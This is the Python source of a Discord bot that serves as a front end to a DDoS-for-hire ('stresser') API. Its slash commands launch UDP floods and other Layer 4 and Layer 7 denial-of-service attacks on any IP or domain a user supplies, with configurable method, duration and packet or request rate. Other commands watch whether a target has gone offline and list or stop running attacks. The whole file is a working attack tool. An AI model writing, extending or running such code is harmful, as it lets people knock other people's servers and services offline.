import os
import re
import time
import logging
import socket
import asyncio
from typing import Optional
from ping3 import ping

import discord
from discord import app_commands
from discord.ext import commands
from dotenv import load_dotenv

from api_client import StresserAPI

load_dotenv()

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
)
log = logging.getLogger("bot")

# ---------- CONFIG ----------
TOKEN           = os.getenv("DISCORD_TOKEN")
API_KEY         = os.getenv("API_KEY")
GUILD_ID        = int(os.getenv("GUILD_ID", "0"))
ALLOWED_ROLE_ID = int(os.getenv("ALLOWED_ROLE_ID", "0"))
LOG_CHANNEL_ID  = int(os.getenv("LOG_CHANNEL_ID", "0"))
ADMIN_ROLE_ID   = int(os.getenv("ADMIN_ROLE_ID", "0"))

ATTACK_GIF_URL = "https://www.pokal.shop/uploads/e060518d-2712-45a9-a82f-b058dd57866e.gif"
FIXED_PPS = 1000000

if not TOKEN or not API_KEY:
    raise SystemExit("DISCORD_TOKEN and API_KEY must be set in .env")

IP_REGEX = re.compile(r"^(?:(?:25[0-5]|2[0-4]\d|[01]?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|[01]?\d?\d)$")

# ---------- COOLDOWN ----------
COOLDOWN_SECONDS = 60
_cooldowns: dict[int, float] = {}

def check_cooldown(user_id: int) -> int:
    last = _cooldowns.get(user_id, 0)
    remain = int(COOLDOWN_SECONDS - (time.time() - last))
    if remain > 0:
        return remain
    _cooldowns[user_id] = time.time()
    return 0

# ---------- BOT ----------
class StresserBot(commands.Bot):
    def __init__(self):
        super().__init__(command_prefix="!", intents=discord.Intents.default())
        self.api = StresserAPI("https://api.shutdown.is", API_KEY)

    async def setup_hook(self):
        if GUILD_ID:
            guild = discord.Object(id=GUILD_ID)
            self.tree.copy_global_to(guild=guild)
            await self.tree.sync(guild=guild)
            log.info(f"Slash commands synced to guild {GUILD_ID}")
        else:
            await self.tree.sync()
            log.info("Slash commands synced globally")

    async def on_ready(self):
        log.info(f"Logged in as {self.user} (ID: {self.user.id})")
        await self.api.get_methods()

    async def close(self):
        await self.api.close()
        await super().close()

bot = StresserBot()

# ---------- AUTOCOMPLETE ----------
async def method_autocomplete(interaction: discord.Interaction, current: str) -> list[app_commands.Choice[str]]:
    methods = await bot.api.get_methods()
    choices = []
    for m in methods:
        name = m.get("name", "")
        fullname = m.get("fullname", "")
        if current.lower() in name.lower() or current.lower() in fullname.lower():
            display_name = f"{name} | {fullname}"[:100]
            choices.append(app_commands.Choice(name=display_name, value=name))
    return choices[:25]

# ---------- HELPER ----------
def has_allowed_role(interaction: discord.Interaction) -> bool:
    if not ALLOWED_ROLE_ID:
        return True
    return any(r.id == ALLOWED_ROLE_ID for r in interaction.user.roles)

async def send_log(embed: discord.Embed):
    if not LOG_CHANNEL_ID:
        return
    ch = bot.get_channel(LOG_CHANNEL_ID)
    if ch:
        try:
            await ch.send(embed=embed)
        except Exception as e:
            log.warning(f"Log error: {e}")

def error_embed(msg: str) -> discord.Embed:
    emb = discord.Embed(description=f"**{msg}**", color=discord.Color.red())
    emb.set_image(url=ATTACK_GIF_URL)
    return emb

def ok_embed(title: str, fields: list[tuple[str, str]]) -> discord.Embed:
    emb = discord.Embed(title=f"**{title}**", color=discord.Color.green())
    for name, value in fields:
        emb.add_field(name=name, value=f"```{value}```", inline=True)
    emb.set_image(url=ATTACK_GIF_URL)
    return emb

# ---------- COMMANDS ----------
@bot.tree.command(name="boom", description="Starts a simple L4 attack (60s)")
@app_commands.describe(ip="Target IP", port="Target Port")
async def boom(interaction: discord.Interaction, ip: str, port: int):
    if not has_allowed_role(interaction):
        return await interaction.response.send_message(embed=error_embed("No permission."), ephemeral=True)

    if not IP_REGEX.match(ip):
        return await interaction.response.send_message(embed=error_embed("Invalid IP."), ephemeral=True)
    if not 1 <= port <= 65535:
        return await interaction.response.send_message(embed=error_embed("Port must be 1-65535."), ephemeral=True)

    cd = check_cooldown(interaction.user.id)
    if cd:
        return await interaction.response.send_message(embed=error_embed(f"Cooldown: wait {cd}s."), ephemeral=True)

    await interaction.response.defer(ephemeral=True)

    result = await bot.api.start_l4(host=ip, port=port, method="UDP-HEX", time=60, pps=FIXED_PPS)

    if result["ok"]:
        emb = ok_embed("L4 Attack Started", [
            ("Target", f"{ip}:{port}"),
            ("Method", "UDP-HEX"),
            ("Duration", "60s"),
        ])
        await interaction.followup.send(embed=emb, ephemeral=True)
    else:
        error_msg = result.get("error", "Unknown error")
        if isinstance(result.get("data"), dict) and "message" in result["data"]:
            error_msg = result["data"]["message"]
        await interaction.followup.send(embed=error_embed(f"API Error [{result['status']}]:\n{error_msg[:1500]}"), ephemeral=True)

    log_emb = discord.Embed(title="L4 Attack Log", color=discord.Color.orange())
    log_emb.add_field(name="User", value=f"{interaction.user.mention} ({interaction.user.id})", inline=False)
    log_emb.add_field(name="Target", value=f"`{ip}:{port}`", inline=True)
    log_emb.add_field(name="Method", value="UDP-HEX", inline=True)
    log_emb.add_field(name="Duration", value="60s", inline=True)
    log_emb.add_field(name="PPS", value=f"{FIXED_PPS:,}", inline=True)
    log_emb.add_field(name="Status", value="SUCCESS" if result["ok"] else f"FAILED ({result['status']})", inline=True)
    await send_log(log_emb)


@bot.tree.command(name="boom_full", description="L4 or L7 attack with specific method")
@app_commands.describe(
    layer="L4 or L7",
    method="Start typing to search methods",
    ip="Target IP or Domain",
    port="L4 only (ignored for L7)",
    time="Duration in seconds (1-300)",
    rps="L7 only: Requests per second (Default 100)"
)
@app_commands.autocomplete(method=method_autocomplete)
@app_commands.choices(
    layer=[
        app_commands.Choice(name="L4 (Network)", value="L4"),
        app_commands.Choice(name="L7 (Application)", value="L7"),
    ]
)
async def boom_full(
    interaction: discord.Interaction,
    layer: app_commands.Choice[str],
    method: str,
    ip: str,
    time: int,
    port: int = 80,
    rps: int = 100
):
    if not has_allowed_role(interaction):
        return await interaction.response.send_message(embed=error_embed("No permission."), ephemeral=True)

    if not IP_REGEX.match(ip) and not re.match(r"^[a-zA-Z0-9.-]+$", ip):
        return await interaction.response.send_message(embed=error_embed("Invalid IP/Domain."), ephemeral=True)
    if not 1 <= time <= 300:
        return await interaction.response.send_message(embed=error_embed("Time must be 1-300."), ephemeral=True)

    cd = check_cooldown(interaction.user.id)
    if cd:
        return await interaction.response.send_message(embed=error_embed(f"Cooldown: wait {cd}s."), ephemeral=True)

    await interaction.response.defer(ephemeral=True)

    if layer.value == "L4":
        if not 1 <= port <= 65535:
            return await interaction.followup.send(embed=error_embed("L4: Port must be 1-65535."), ephemeral=True)
        result = await bot.api.start_l4(host=ip, port=port, method=method, time=time, pps=FIXED_PPS)
    else:
        result = await bot.api.start_l7(host=ip, method=method, time=time, rps=rps)

    if result["ok"]:
        fields = [("Target", ip), ("Method", method), ("Duration", f"{time}s"), ("Layer", layer.value)]
        if layer.value == "L4":
            fields.append(("Port", str(port)))
        else:
            fields.append(("RPS", str(rps)))
            
        emb = ok_embed(f"{layer.value} Attack Started", fields)
        await interaction.followup.send(embed=emb, ephemeral=True)
    else:
        error_msg = result.get("error", "Unknown error")
        if isinstance(result.get("data"), dict) and "message" in result["data"]:
            error_msg = result["data"]["message"]
        await interaction.followup.send(embed=error_embed(f"API Error [{result['status']}]:\n{error_msg[:1500]}"), ephemeral=True)

    log_emb = discord.Embed(title=f"{layer.value} Attack Log", color=discord.Color.orange())
    log_emb.add_field(name="User", value=f"{interaction.user.mention} ({interaction.user.id})", inline=False)
    log_emb.add_field(name="Target", value=f"`{ip}`", inline=True)
    log_emb.add_field(name="Method", value=method, inline=True)
    log_emb.add_field(name="Duration", value=f"{time}s", inline=True)
    if layer.value == "L4":
        log_emb.add_field(name="Port", value=str(port), inline=True)
        log_emb.add_field(name="PPS", value=f"{FIXED_PPS:,}", inline=True)
    else:
        log_emb.add_field(name="RPS", value=str(rps), inline=True)
    log_emb.add_field(name="Status", value="SUCCESS" if result["ok"] else f"FAILED ({result['status']})", inline=True)
    await send_log(log_emb)


@bot.tree.command(name="pinger", description="Monitors an IP/Port and alerts you when it goes offline.")
@app_commands.describe(ip="Target IP or Domain", port="Target Port to monitor")
async def pinger(interaction: discord.Interaction, ip: str, port: int):
    if not has_allowed_role(interaction):
        return await interaction.response.send_message(embed=error_embed("No permission."), ephemeral=True)

    if not IP_REGEX.match(ip) and not re.match(r"^[a-zA-Z0-9.-]+$", ip):
        return await interaction.response.send_message(embed=error_embed("Invalid IP/Domain."), ephemeral=True)

    # Bestätigung für den User
    start_emb = discord.Embed(
        title="Pinger Started",
        description=f"Monitoring **{ip}:{port}**. I will alert you when it goes offline.",
        color=discord.Color.blue()
    )
    await interaction.response.send_message(embed=start_emb, ephemeral=True)
    
    # Speichere den User, damit wir ihn pingen können
    user_to_alert = interaction.user.mention
    channel = interaction.channel

    # Starte die Überwachung im Hintergrund
    asyncio.create_task(monitor_target(ip, port, channel, user_to_alert))

async def monitor_target(ip: str, port: int, channel: discord.TextChannel, user_mention: str):
    is_online = True
    fail_count = 0
    
    while True:
        await asyncio.sleep(5) # Alle 5 Sekunden prüfen
        
        is_reachable = False
        
        # 1. ICMP Ping testen
        try:
            ping_res = ping(ip, timeout=2)
            if ping_res is not None:
                is_reachable = True
        except Exception:
            pass

        # 2. TCP Port testen (falls ICMP blockiert ist)
        if not is_reachable:
            try:
                _, writer = await asyncio.wait_for(asyncio.open_connection(ip, port), timeout=2.0)
                is_reachable = True
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass

        # Auswertung
        if not is_reachable:
            fail_count += 1
            # Erst nach 2 fehlgeschlagenen Versuchen als offline werten (verhindert Fake-Timeouts)
            if fail_count >= 2 and is_online: 
                is_online = False
                
                # Offline Embed
                off_emb = discord.Embed(
                    title="TARGET OFFLINE",
                    description=f"The target **{ip}:{port}** is not responding! (Timeout)\n{user_mention}",
                    color=discord.Color.dark_red()
                )
                await channel.send(embed=off_emb)
                return # Stoppt die Überwachung nach Offline-Meldung
        else:
            fail_count = 0
            if not is_online:
                # Falls er wieder online geht, während wir noch warten (falls wir das return oben entfernen)
                is_online = True


@bot.tree.command(name="running", description="Shows all currently running attacks")
async def running(interaction: discord.Interaction):
    if not has_allowed_role(interaction):
        return await interaction.response.send_message(embed=error_embed("No permission."), ephemeral=True)

    await interaction.response.defer(ephemeral=True)
    result = await bot.api.get_running()

    if result["ok"]:
        data = result["data"].get("data", [])
        if not data:
            return await interaction.followup.send("No attacks currently running.", ephemeral=True)
        
        emb = discord.Embed(title="Currently Running Attacks", color=discord.Color.blue())
        for attack in data:
            target = attack.get("target", "Unknown")
            method = attack.get("method", "Unknown")
            time_left = attack.get("time_left", "?")
            emb.add_field(name=f"{method} on {target}", value=f"Time left: {time_left}s", inline=False)
        
        await interaction.followup.send(embed=emb, ephemeral=True)
    else:
        await interaction.followup.send(embed=error_embed(f"API Error: {result.get('error')}"), ephemeral=True)


class ConfirmView(discord.ui.View):
    def __init__(self, author_id: int):
        super().__init__(timeout=30)
        self.author_id = author_id
        self.value: Optional[bool] = None

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        return interaction.user.id == self.author_id

    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.danger)
    async def confirm(self, interaction: discord.Interaction, button: discord.ui.Button):
        self.value = True
        await interaction.response.defer()
        self.stop()

    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.secondary)
    async def cancel(self, interaction: discord.Interaction, button: discord.ui.Button):
        self.value = False
        await interaction.response.defer()
        self.stop()

@bot.tree.command(name="stop", description="Stops all running attacks")
async def stop(interaction: discord.Interaction):
    if not has_allowed_role(interaction):
        return await interaction.response.send_message(embed=error_embed("No permission."), ephemeral=True)

    view = ConfirmView(interaction.user.id)
    await interaction.response.send_message("**Stop all running attacks?**", view=view, ephemeral=True)

    await view.wait()

    if view.value is not True:
        return await interaction.followup.send(embed=error_embed("Cancelled."), ephemeral=True)

    result = await bot.api.stop_attack()
    if result["ok"]:
        await interaction.followup.send(embed=ok_embed("Attacks Stopped", [("Status", "OK")]), ephemeral=True)
    else:
        await interaction.followup.send(embed=error_embed(f"Error [{result['status']}]"), ephemeral=True)

    log_emb = discord.Embed(title="STOP ALL", color=discord.Color.dark_red())
    log_emb.add_field(name="User", value=interaction.user.mention)
    log_emb.add_field(name="Result", value="OK" if result["ok"] else "FAILED")
    await send_log(log_emb)

# ---------- MAIN ----------
if __name__ == "__main__":
    bot.run(TOKEN)